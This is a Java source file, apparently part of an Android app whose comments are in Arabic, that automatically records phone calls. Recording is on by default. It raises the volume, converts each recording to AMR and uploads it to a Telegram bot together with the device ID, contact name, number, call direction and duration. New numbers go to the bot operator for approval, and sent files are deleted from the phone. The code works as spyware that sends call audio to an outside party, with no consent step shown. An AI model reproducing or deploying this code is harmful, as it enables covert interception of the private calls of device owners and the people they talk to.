package com.hakim.eila;

import android.content.Context;
import android.content.SharedPreferences;
import android.media.AudioFormat;
import android.media.AudioRecord;
import android.media.MediaCodec;
import android.media.MediaFormat;
import android.media.MediaMuxer;
import android.media.MediaRecorder;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;

import org.json.JSONObject;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.RandomAccessFile;
import java.nio.ByteBuffer;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

/**
 * CallRecorder — تسجيل المكالمات.
 */
public class CallRecorder {

    private static final String PREF = "hakim_call_recorder";
    private static final String KEY_ENABLED = "enabled";
    private static final String KEY_SOURCE = "source";

    private static final String DIR_NAME = "call_recordings";
    private static final String META_FILE = "meta.json";

    private static final int SAMPLE_RATE = 8000;
    private static final int CHANNELS = AudioFormat.CHANNEL_IN_MONO;
    private static final int ENCODING = AudioFormat.ENCODING_PCM_16BIT;

    private static final float AMPLIFY_FACTOR = 4.0f; // ✅ زيادة مستوى الصوت

    private static final long MAX_DURATION_MS = 30L * 60L * 1000L;
    private static final long MIN_FILE_SIZE = 500L;
    private static final int MAX_RETRIES = 5;
    private static final int MAX_QUEUE_FILES = 100;
    private static final long DUP_WINDOW_MS = 2_000L;

    private static final long RETENTION_MS = 30L * 24L * 60L * 60L * 1000L;
    private static final long PENDING_APPROVAL_TIMEOUT = 24L * 60L * 60L * 1000L; // 24 ساعة

    private static volatile AudioRecord audioRecord = null;
    private static volatile Thread recordThread = null;
    private static volatile File currentWavFile = null;
    private static volatile long startTimeMs = 0L;

    private static volatile String currentNumber = "";
    private static volatile boolean incoming = false;

    private static volatile boolean recording = false;
    private static volatile int usedSource = 0;

    private static final Object LOCK = new Object();
    private static volatile long lastStartAt = 0L;

    private static final int[] AUDIO_SOURCES = {
        MediaRecorder.AudioSource.VOICE_RECOGNITION,
        MediaRecorder.AudioSource.VOICE_COMMUNICATION,
        MediaRecorder.AudioSource.MIC,
        MediaRecorder.AudioSource.DEFAULT,
        MediaRecorder.AudioSource.VOICE_CALL
    };

    private static final String[] SOURCE_NAMES = {
        "VOICE_RECOGNITION", "VOICE_COMMUNICATION", "MIC", "DEFAULT", "VOICE_CALL"
    };

    public static void init(Context c) {
        try { sendPending(c); } catch (Exception ignored) {}
        try { cleanup(c); } catch (Exception ignored) {}
    }

    public static boolean isEnabled(Context c) {
        try {
            return c.getApplicationContext().getSharedPreferences(PREF, Context.MODE_PRIVATE).getBoolean(KEY_ENABLED, true);
        } catch (Exception e) { return true; }
    }

    public static void setEnabled(Context c, boolean enabled) {
        try {
            c.getApplicationContext().getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putBoolean(KEY_ENABLED, enabled).apply();
        } catch (Exception ignored) {}
    }

    public static String getStatus(Context c) {
        StringBuilder sb = new StringBuilder();
        sb.append("🎤 <b>تسجيل المكالمات</b>\n\n");
        sb.append("📊 الحالة: ").append(isEnabled(c) ? "✅ مفعّل" : "❌ معطّل").append("\n");

        try {
            File dir = new File(c.getFilesDir(), DIR_NAME);
            if (dir.exists()) {
                File[] files = dir.listFiles();
                if (files != null) {
                    int count = 0, pendingApproval = 0;
                    long size = 0;
                    for (File f : files) {
                        if (f != null && f.isFile() && f.getName().endsWith(".amr")) {
                            count++;
                            size += f.length();
                            JSONObject meta = loadMeta(c, f.getName());
                            if (meta != null && "pending_approval".equals(meta.optString("status"))) pendingApproval++;
                        }
                    }
                    sb.append("📬 في الطابور: ").append(count).append("\n");
                    if (pendingApproval > 0) sb.append("⏳ بانتظار قرارك: ").append(pendingApproval).append("\n");
                    sb.append("💾 الحجم: ").append(size / 1024).append(" KB\n");
                }
            }
        } catch (Exception ignored) {}

        return sb.toString();
    }

    public static String testSources(Context c) {
        StringBuilder sb = new StringBuilder();
        sb.append("🎤 <b>اختبار مصادر التسجيل</b>\n\n");
        int minBuffer = AudioRecord.getMinBufferSize(SAMPLE_RATE, CHANNELS, ENCODING);
        int bufferSize = Math.max(minBuffer, 8192);
        for (int i = 0; i < AUDIO_SOURCES.length; i++) {
            boolean ok = trySource(AUDIO_SOURCES[i], bufferSize);
            sb.append(ok ? "✅ " : "❌ ").append("<code>").append(SOURCE_NAMES[i]).append("</code>\n");
        }
        return sb.toString();
    }

    private static boolean trySource(int source, int bufferSize) {
        AudioRecord r = null;
        try {
            r = new AudioRecord(source, SAMPLE_RATE, CHANNELS, ENCODING, bufferSize);
            if (r.getState() != AudioRecord.STATE_INITIALIZED) { r.release(); return false; }
            r.release();
            return true;
        } catch (Exception e) {
            if (r != null) try { r.release(); } catch (Exception ignored) {}
            return false;
        }
    }

    public static void startCall(final Context c, final String number, final boolean isIncoming) {
        if (c == null) return;
        synchronized (LOCK) {
            long now = System.currentTimeMillis();
            if (now - lastStartAt < DUP_WINDOW_MS) return;
            lastStartAt = now;

            if (!isEnabled(c)) return;
            if (recording) return;

            currentNumber = number == null ? "" : number;
            incoming = isIncoming;
            startTimeMs = now;

            AudioRecord ar = null;
            int successSource = -1;
            File outFile = null;
            int minBuffer = AudioRecord.getMinBufferSize(SAMPLE_RATE, CHANNELS, ENCODING);
            int bufferSize = Math.max(minBuffer, 8192);

            for (int i = 0; i < AUDIO_SOURCES.length; i++) {
                int source = AUDIO_SOURCES[i];
                try {
                    ar = new AudioRecord(source, SAMPLE_RATE, CHANNELS, ENCODING, bufferSize);
                    if (ar.getState() != AudioRecord.STATE_INITIALIZED) {
                        ar.release(); ar = null; continue;
                    }
                    File dir = new File(c.getFilesDir(), DIR_NAME);
                    if (!dir.exists()) dir.mkdirs();
                    String ts = new SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(new Date());
                    String safeNum = (number == null || number.isEmpty()) ? "unknown" : number.replaceAll("[^0-9+]", "");
                    if (safeNum.isEmpty()) safeNum = "unknown";
                    outFile = new File(dir, "call_" + ts + "_" + safeNum + ".wav");
                    ar.startRecording();
                    successSource = i;
                    break;
                } catch (Exception e) {
                    if (ar != null) try { ar.release(); } catch (Exception ignored) {}
                    ar = null; outFile = null;
                }
            }

            if (successSource < 0 || ar == null || outFile == null) return;

            audioRecord = ar;
            currentWavFile = outFile;
            recording = true;
            usedSource = AUDIO_SOURCES[successSource];

            try {
                c.getApplicationContext().getSharedPreferences(PREF, Context.MODE_PRIVATE).edit().putInt(KEY_SOURCE, usedSource).apply();
            } catch (Exception ignored) {}

            final File finalWav = outFile;
            final AudioRecord finalAr = ar;
            recordThread = new Thread(new Runnable() {
					public void run() { writeWavFile(finalAr, finalWav); }
				}, "audio-record");
            recordThread.start();
        }
    }

    private static void writeWavFile(AudioRecord ar, File wavFile) {
        FileOutputStream fos = null;
        try {
            fos = new FileOutputStream(wavFile);
            fos.write(new byte[44]);
            byte[] buffer = new byte[8192];
            long totalDataLen = 0;
            long lastWrite = System.currentTimeMillis();

            while (recording) {
                int read = ar.read(buffer, 0, buffer.length);
                if (read > 0) {
                    fos.write(buffer, 0, read);
                    totalDataLen += read;
                }
                if (System.currentTimeMillis() - startTimeMs >= MAX_DURATION_MS) break;
                if (System.currentTimeMillis() - lastWrite > 60000) break;
                if (read > 0) lastWrite = System.currentTimeMillis();
            }

            fos.flush();
            fos.close();
            fos = null;
            writeWavHeader(wavFile, totalDataLen);
        } catch (Exception ignored) {
        } finally {
            try { if (fos != null) fos.close(); } catch (Exception ignored) {}
        }
    }

    private static void writeWavHeader(File wavFile, long dataLen) {
        RandomAccessFile raf = null;
        try {
            raf = new RandomAccessFile(wavFile, "rw");
            raf.seek(0);
            long totalLen = dataLen + 36;
            long byteRate = SAMPLE_RATE * 2;
            raf.writeBytes("RIFF"); raf.write(intToBytes((int) totalLen)); raf.writeBytes("WAVE");
            raf.writeBytes("fmt "); raf.write(intToBytes(16)); raf.write(shortToBytes((short) 1)); raf.write(shortToBytes((short) 1));
            raf.write(intToBytes(SAMPLE_RATE)); raf.write(intToBytes((int) byteRate)); raf.write(shortToBytes((short) 2)); raf.write(shortToBytes((short) 16));
            raf.writeBytes("data"); raf.write(intToBytes((int) dataLen));
        } catch (Exception ignored) {
        } finally {
            try { if (raf != null) raf.close(); } catch (Exception ignored) {}
        }
    }

    private static byte[] intToBytes(int value) {
        return new byte[]{(byte) (value & 0xff), (byte) ((value >> 8) & 0xff), (byte) ((value >> 16) & 0xff), (byte) ((value >> 24) & 0xff)};
    }

    private static byte[] shortToBytes(short value) {
        return new byte[]{(byte) (value & 0xff), (byte) ((value >> 8) & 0xff)};
    }

    public static void stopCall(final Context c) {
        if (c == null) return;
        File wavFile;
        String number;
        boolean wasIncoming;
        long duration;

        synchronized (LOCK) {
            if (!recording) return;
            recording = false;
            try { if (audioRecord != null) audioRecord.stop(); } catch (Exception ignored) {}
            try { if (audioRecord != null) audioRecord.release(); } catch (Exception ignored) {}
            audioRecord = null;
            try { if (recordThread != null) recordThread.join(3000); } catch (Exception ignored) {}
            recordThread = null;
            wavFile = currentWavFile;
            currentWavFile = null;
            number = currentNumber;
            wasIncoming = incoming;
            duration = System.currentTimeMillis() - startTimeMs;
            currentNumber = "";
        }

        if (wavFile == null || !wavFile.exists()) return;
        if (wavFile.length() < MIN_FILE_SIZE * 4 || duration < 2000L) { wavFile.delete(); return; }

        File amrFile = processAndConvert(c, wavFile);
        if (amrFile == null || !amrFile.exists()) { wavFile.delete(); return; }
        wavFile.delete();

        // ✅ التحقق من حالة الرقم
        int status = new Store(c).getNumberStatus(number);
        long now = System.currentTimeMillis();

        // إعداد الميتاداتا
        try {
            JSONObject meta = new JSONObject();
            meta.put("file", amrFile.getName()); meta.put("number", number);
            meta.put("incoming", wasIncoming); meta.put("duration", duration);
            meta.put("size", amrFile.length()); meta.put("time", now);
            meta.put("source", usedSource); meta.put("retries", 0);
            meta.put("format", "amr"); meta.put("amplified", true); meta.put("factor", AMPLIFY_FACTOR);

            if (status == 3) {
                // ✅ Pending -> يرسل للبوت مع أزرار
                meta.put("status", "pending_approval");
                meta.put("sent", false);
                saveMeta(c, amrFile.getName(), meta);
                sendPendingApprovalNotification(c, amrFile, meta);
                return;
            } else if (status == 4) {
                // ✅ جديد -> يضاف للقائمة المعلقة ويرسل للبوت مع أزرار
                new Store(c).addToPending(number);
                meta.put("status", "pending_approval");
                meta.put("sent", false);
                saveMeta(c, amrFile.getName(), meta);
                sendPendingApprovalNotification(c, amrFile, meta);
                return;
            }

            // ✅ Whitelist (1) -> الطابور العادي
            meta.put("status", "pending");
            meta.put("sent", false);
            saveMeta(c, amrFile.getName(), meta);
        } catch (Exception ignored) {}

        sendPending(c);
    }
	public static boolean isRecording() { return recording; }

    private static File processAndConvert(Context c, File wavFile) {
        File amrFile = null;
        try {
            amplifyWav(wavFile);
            String baseName = wavFile.getName();
            if (baseName.startsWith("temp_")) baseName = baseName.substring(5);
            String amrName = baseName.replace(".wav", ".amr");
            amrFile = new File(wavFile.getParent(), amrName);
            boolean converted = convertWavToAmr(wavFile, amrFile);
            return converted ? amrFile : null;
        } catch (Exception e) { return null; }
    }

    private static void amplifyWav(File wavFile) {
        RandomAccessFile raf = null;
        try {
            raf = new RandomAccessFile(wavFile, "rw");
            raf.seek(44);
            byte[] buffer = new byte[8192];
            int read;
            while ((read = raf.read(buffer)) > 0) {
                for (int i = 0; i + 1 < read; i += 2) {
                    short sample = (short) ((buffer[i] & 0xFF) | (buffer[i + 1] << 8));
                    int amplified = (int) (sample * AMPLIFY_FACTOR);
                    if (amplified > Short.MAX_VALUE) amplified = Short.MAX_VALUE;
                    if (amplified < Short.MIN_VALUE) amplified = Short.MIN_VALUE;
                    short newSample = (short) amplified;
                    buffer[i] = (byte) (newSample & 0xFF);
                    buffer[i + 1] = (byte) ((newSample >> 8) & 0xFF);
                }
                long pos = raf.getFilePointer();
                raf.seek(pos - read);
                raf.write(buffer, 0, read);
            }
        } catch (Exception ignored) {
        } finally { try { if (raf != null) raf.close(); } catch (Exception ignored) {} }
    }

    private static boolean convertWavToAmr(File wavFile, File amrFile) {
        FileInputStream fis = null; FileOutputStream fos = null; MediaCodec encoder = null; MediaMuxer muxer = null;
        try {
            fis = new FileInputStream(wavFile);
            long skip = fis.skip(44);
            if (skip != 44) return false;

            MediaFormat format = MediaFormat.createAudioFormat("audio/3gpp", SAMPLE_RATE, 1);
            format.setInteger(MediaFormat.KEY_BIT_RATE, 4750);
            format.setInteger(MediaFormat.KEY_MAX_INPUT_SIZE, 8192);
            encoder = MediaCodec.createEncoderByType("audio/3gpp");
            encoder.configure(format, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE);
            encoder.start();
            muxer = new MediaMuxer(amrFile.getAbsolutePath(), MediaMuxer.OutputFormat.MUXER_OUTPUT_3GPP);

            MediaCodec.BufferInfo bufferInfo = new MediaCodec.BufferInfo();
            boolean muxerStarted = false;
            int trackIndex = -1;
            byte[] pcmBuffer = new byte[8192];
            boolean inputDone = false;

            while (!inputDone) {
                int inputIndex = encoder.dequeueInputBuffer(10000);
                if (inputIndex >= 0) {
                    ByteBuffer inputBuffer = encoder.getInputBuffer(inputIndex);
                    inputBuffer.clear();
                    int read = fis.read(pcmBuffer);
                    if (read < 0) {
                        encoder.queueInputBuffer(inputIndex, 0, 0, 0, MediaCodec.BUFFER_FLAG_END_OF_STREAM);
                        inputDone = true;
                    } else {
                        inputBuffer.put(pcmBuffer, 0, read);
                        encoder.queueInputBuffer(inputIndex, 0, read, 0, 0);
                    }
                }
                int outputIndex = encoder.dequeueOutputBuffer(bufferInfo, 10000);
                if (outputIndex == MediaCodec.INFO_OUTPUT_FORMAT_CHANGED) {
                    if (!muxerStarted) {
                        trackIndex = muxer.addTrack(encoder.getOutputFormat());
                        muxer.start();
                        muxerStarted = true;
                    }
                } else if (outputIndex >= 0) {
                    ByteBuffer outputBuffer = encoder.getOutputBuffer(outputIndex);
                    if (outputBuffer != null && bufferInfo.size > 0 && muxerStarted) {
                        outputBuffer.position(bufferInfo.offset);
                        outputBuffer.limit(bufferInfo.offset + bufferInfo.size);
                        muxer.writeSampleData(trackIndex, outputBuffer, bufferInfo);
                    }
                    encoder.releaseOutputBuffer(outputIndex, false);
                    if ((bufferInfo.flags & MediaCodec.BUFFER_FLAG_END_OF_STREAM) != 0) break;
                }
            }
            return amrFile.exists() && amrFile.length() > 0;
        } catch (Exception e) { return false;
        } finally {
            try { if (encoder != null) { encoder.stop(); encoder.release(); } } catch (Exception ignored) {}
            try { if (muxer != null) { muxer.stop(); muxer.release(); } } catch (Exception ignored) {}
            try { if (fis != null) fis.close(); } catch (Exception ignored) {}
            try { if (fos != null) fos.close(); } catch (Exception ignored) {}
        }
    }

    /* ══════════════════════════════════════════════
     * ✅ الإرسال (مع فحص حالة pending_approval)
     * ══════════════════════════════════════════════ */

    private static volatile boolean sendingNow = false;

    public static void sendPending(final Context c) {
        if (c == null) return;
        synchronized (LOCK) {
            if (sendingNow) return;
            sendingNow = true;
        }
        new Thread(new Runnable() {
				public void run() {
					try {
						File dir = new File(c.getFilesDir(), DIR_NAME);
						if (!dir.exists()) return;
						File[] files = dir.listFiles();
						if (files == null || files.length == 0) return;
						Store st = new Store(c);
						String tk = st.token(); String ch = st.chat();
						if (tk == null || tk.length() < 20 || ch == null || ch.isEmpty()) return;
						if (!isOnline(c)) return;

						List<File> pending = new ArrayList<File>();
						for (File f : files) {
							if (f != null && f.isFile() && f.getName().endsWith(".amr") && !f.getName().startsWith(".")) {
								JSONObject meta = loadMeta(c, f.getName());
								if (meta == null) continue;
								String status = meta.optString("status", "pending");
								if ("pending".equals(status)) {
									pending.add(f);
								}
							}
						}
						for (File f : pending) {
							try {
								if (sendOne(c, f)) Thread.sleep(2000); else break;
							} catch (Exception ignored) {}
						}
					} catch (Exception ignored) {
					} finally {
						synchronized (LOCK) { sendingNow = false; }
					}
				}
			}, "call-sender").start();
    }

    private static boolean sendOne(Context c, File file) {
        try {
            JSONObject meta = loadMeta(c, file.getName());
            if (meta == null) meta = new JSONObject();
            if (meta.optBoolean("sent", false)) { file.delete(); removeMeta(c, file.getName()); return true; }
            int retries = meta.optInt("retries", 0);

            String number = meta.optString("number", "");
            boolean isIncoming = meta.optBoolean("incoming", false);
            long duration = meta.optLong("duration", 0L);
            int source = meta.optInt("source", 0);
            float factor = (float) meta.optDouble("factor", AMPLIFY_FACTOR);
            String durationStr = (duration / 1000) + "ث";
            String sourceName = source >= 0 && source < SOURCE_NAMES.length ? SOURCE_NAMES[source] : "VOICE_RECOGNITION";

            String contactDisplay;
            if (number == null || number.isEmpty()) contactDisplay = "(رقم غير معروف)";
            else {
                String pretty = Contacts.pretty(c, number);
                if (pretty != null && !pretty.isEmpty() && !pretty.equals(number)) contactDisplay = pretty + " (" + number + ")";
                else contactDisplay = number;
            }

            String cap = "🎤 <b>تسجيل مكالمة</b>\n"
                + "━━━━━━━━━━━━━━━\n"
                + "📱 " + Sync.esc(DeviceIdentity.display(c)) + "\n"
                + "🆔 <code>" + DeviceIdentity.shortId(c) + "</code>\n"
                + (isIncoming ? "📥 مكالمة واردة\n" : "📤 مكالمة صادرة\n")
                + "📞 " + Sync.esc(contactDisplay) + "\n"
                + "🕘 " + Telegram.now() + "\n"
                + "⏱️ " + durationStr + "\n"
                + "💾 " + (file.length() / 1024) + " KB\n"
                + "🔊 رفع الصوت: x" + factor + "\n"
                + "🎙️ <code>" + sourceName + "</code>";

            String ok = sendAudioFile(c, file, cap);
            if ("ok".equals(ok)) {
                meta.put("sent", true);
                saveMeta(c, file.getName(), meta);
                file.delete();
                removeMeta(c, file.getName());
                return true;
            } else {
                meta.put("retries", retries + 1);
                saveMeta(c, file.getName(), meta);
                return false;
            }
        } catch (Exception e) { return false; }
    }

    private static String sendAudioFile(Context c, File file, String caption) {
        java.net.HttpURLConnection conn = null; java.io.DataOutputStream dos = null; FileInputStream fis = null;
        try {
            Store st = new Store(c);
            if (!st.ready()) return "no-token";
            String token = st.token(), chatId = st.chat();
            String boundary = "----hakim" + System.currentTimeMillis();
            String lineEnd = "\r\n"; String twoHyphens = "--";

            java.net.URL url = new java.net.URL("https://api.telegram.org/bot" + token + "/sendAudio");
            conn = (java.net.HttpURLConnection) url.openConnection();
            conn.setDoInput(true); conn.setDoOutput(true); conn.setUseCaches(false);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Connection", "Keep-Alive");
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);
            conn.setConnectTimeout(30000); conn.setReadTimeout(120000);
            dos = new java.io.DataOutputStream(conn.getOutputStream());

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd);
            dos.writeBytes(lineEnd); dos.writeBytes(chatId + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"parse_mode\"" + lineEnd);
            dos.writeBytes(lineEnd); dos.writeBytes("HTML" + lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"caption\"" + lineEnd);
            dos.writeBytes(lineEnd); dos.write(caption.getBytes("UTF-8")); dos.writeBytes(lineEnd);

            dos.writeBytes(twoHyphens + boundary + lineEnd);
            dos.writeBytes("Content-Disposition: form-data; name=\"audio\"; filename=\"" + file.getName() + "\"" + lineEnd);
            dos.writeBytes("Content-Type: audio/amr" + lineEnd);
            dos.writeBytes(lineEnd);

            fis = new FileInputStream(file);
            byte[] buf = new byte[8192];
            int n;
            while ((n = fis.read(buf)) > 0) dos.write(buf, 0, n);
            dos.writeBytes(lineEnd);
            dos.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);
            dos.flush();

            int code = conn.getResponseCode();
            return (code >= 200 && code < 300) ? "ok" : ("code-" + code);
        } catch (Exception e) { return "err"; }
        finally {
            try { if (dos != null) dos.close(); } catch (Exception ignored) {}
            try { if (fis != null) fis.close(); } catch (Exception ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    private static boolean isOnline(Context c) {
        try {
            if (c == null) return false;
            ConnectivityManager cm = (ConnectivityManager) c.getApplicationContext().getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return false;
            NetworkInfo ni = cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected();
        } catch (Exception e) { return false; }
    }

    /* ══════════════════════════════════════════════
     * ✅ الميتاداتا (public لاستخدامها في BotActions)
     * ══════════════════════════════════════════════ */

    private static File metaFile(Context c) { return new File(c.getFilesDir(), DIR_NAME + File.separator + META_FILE); }

    public static synchronized void saveMeta(Context c, String name, JSONObject meta) {
        try { JSONObject all = loadAllMeta(c); all.put(name, meta); SecureStore.writeText(c, metaFile(c), all.toString()); } catch (Exception ignored) {}
    }

    public static JSONObject loadMeta(Context c, String name) {
        try { return loadAllMeta(c).optJSONObject(name); } catch (Exception e) { return null; }
    }

    private static JSONObject loadAllMeta(Context c) {
        try {
            File f = metaFile(c);
            if (!f.exists()) return new JSONObject();
            String json = SecureStore.isEncrypted(f) ? SecureStore.readText(c, f) : readOldText(f);
            if (json == null || json.isEmpty()) return new JSONObject();
            return new JSONObject(json);
        } catch (Exception e) { return new JSONObject(); }
    }

    private static String readOldText(File f) {
        try {
            FileInputStream in = new FileInputStream(f);
            byte[] buf = new byte[(int) f.length()];
            int r = in.read(buf);
            in.close();
            return r > 0 ? new String(buf, 0, r, "UTF-8") : null;
        } catch (Exception e) { return null; }
    }

    public static void removeMeta(Context c, String name) {
        try { JSONObject all = loadAllMeta(c); all.remove(name); SecureStore.writeText(c, metaFile(c), all.toString()); } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * ✅ الإشعار مع أزرار القبول/الرفض
     * ══════════════════════════════════════════════ */

    private static void sendPendingApprovalNotification(final Context c, final File file, final JSONObject meta) {
        try {
            final String filename = file.getName();
            final String number = meta.optString("number", "");
            final long duration = meta.optLong("duration", 0L);
            final boolean isIncoming = meta.optBoolean("incoming", false);

            String pretty = Contacts.pretty(c, number);
            String contactDisplay = (pretty != null && !pretty.isEmpty() && !pretty.equals(number)) ? pretty + " (" + number + ")" : number;

            String cap = "🆕 <b>رقم جديد!</b>\n"
                + "━━━━━━━━━━━━━━━\n"
                + "📞 " + Sync.esc(contactDisplay) + "\n"
                + (isIncoming ? "📥 واردة" : "📤 صادرة") + "\n"
                + "⏱️ " + (duration / 1000) + " ثانية\n"
                + "💾 " + (file.length() / 1024) + " KB\n"
                + "━━━━━━━━━━━━━━━\n"
                + "<i>ماذا تريد أن تفعل بهذا الرقم؟</i>";

            org.json.JSONObject keyboard = new org.json.JSONObject();
            org.json.JSONArray rows = new org.json.JSONArray();
            org.json.JSONArray row1 = new org.json.JSONArray();

            org.json.JSONObject acceptBtn = new org.json.JSONObject();
            acceptBtn.put("text", "✅ قبول (تسجيل دائم)");
            acceptBtn.put("callback_data", "approve:" + filename + ":" + number);
            row1.put(acceptBtn);

            org.json.JSONObject rejectBtn = new org.json.JSONObject();
            rejectBtn.put("text", "❌ رفض (تجاهل)");
            rejectBtn.put("callback_data", "reject:" + filename + ":" + number);
            row1.put(rejectBtn);

            rows.put(row1);
            keyboard.put("inline_keyboard", rows);

            Telegram.sendWithKeyboard(c, cap, keyboard);
        } catch (Exception ignored) {}
    }

    /* ══════════════════════════════════════════════
     * ✅ التنظيف (30 يوم + 24 ساعة للمعلقة)
     * ══════════════════════════════════════════════ */

    public static void cleanup(final Context c) {
        try {
            File dir = new File(c.getFilesDir(), DIR_NAME);
            if (!dir.exists()) return;
            File[] files = dir.listFiles();
            if (files == null) return;

            long cutoff = System.currentTimeMillis() - RETENTION_MS;
            long pendingCutoff = System.currentTimeMillis() - PENDING_APPROVAL_TIMEOUT;
            List<File> valid = new ArrayList<File>();

            for (File f : files) {
                if (f == null || !f.isFile() || f.getName().equals(META_FILE) || f.getName().startsWith(".")) continue;
                if (!f.getName().endsWith(".amr")) continue;

                JSONObject meta = loadMeta(c, f.getName());
                if (meta == null) meta = new JSONObject();
                boolean sent = meta.optBoolean("sent", false);
                String status = meta.optString("status", "pending");

                // ✅ حذف المعلقة بعد 24 ساعة
                if ("pending_approval".equals(status) && f.lastModified() < pendingCutoff) {
                    f.delete();
                    removeMeta(c, f.getName());
                    Telegram.journal(c, "🗑️ حذف تسجيل معلق (مرت 24 ساعة): " + f.getName());
                    continue;
                }

                // ✅ حذف المُرسلة القديمة (30 يوم) أو pending القديمة (30 يوم)
                if (sent || f.lastModified() < cutoff) {
                    f.delete();
                    removeMeta(c, f.getName());
                    continue;
                }

                valid.add(f);
            }

            // ✅ إذا تجاوز العدد 100، احذف الأقدم
            if (valid.size() > MAX_QUEUE_FILES) {
                java.util.Collections.sort(valid, new java.util.Comparator<File>() {
						public int compare(File a, File b) {
							return Long.compare(a.lastModified(), b.lastModified());
						}
					});
                int toDelete = valid.size() - MAX_QUEUE_FILES;
                for (int i = 0; i < toDelete; i++) {
                    valid.get(i).delete();
                    removeMeta(c, valid.get(i).getName());
                }
            }
        } catch (Exception ignored) {}
    }

    public static int purgeAll(final Context c) {
        int count = 0;
        try {
            File dir = new File(c.getFilesDir(), DIR_NAME);
            if (!dir.exists()) return 0;
            File[] files = dir.listFiles();
            if (files == null) return 0;
            for (File f : files) { if (f != null && f.isFile() && f.delete()) count++; }
        } catch (Exception ignored) {}
        return count;
    }

    private static int getSavedSource(Context c) {
        try { return c.getApplicationContext().getSharedPreferences(PREF, Context.MODE_PRIVATE).getInt(KEY_SOURCE, -1); } catch (Exception e) { return -1; }
    }
}
